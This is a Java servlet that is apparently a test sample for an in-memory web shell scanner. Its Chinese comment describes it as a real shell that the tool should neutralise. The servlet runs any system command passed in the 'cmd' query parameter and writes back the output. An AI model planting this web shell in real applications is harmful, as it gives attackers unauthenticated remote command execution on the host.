package shelltest;

import java.io.IOException;
import java.io.PrintWriter;

import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

/**
 * 真实 Servlet 型内存马样本：/cmdsh?cmd=... 执行系统命令并回显。
 * 查杀后 doGet 方法体被清空，返回 200 空响应。
 */
public class CmdServletShellJakarta extends HttpServlet {

    @Override
    protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        String cmd = req.getParameter("cmd");
        resp.setContentType("text/plain;charset=utf-8");
        PrintWriter writer = resp.getWriter();
        if (cmd == null || cmd.isEmpty()) {
            writer.write("usage: /cmdsh?cmd=<command>\n");
            return;
        }
        try {
            writer.write(CmdExec.run(cmd));
        } catch (Exception e) {
            writer.write("exec failed: " + e);
        }
    }
}
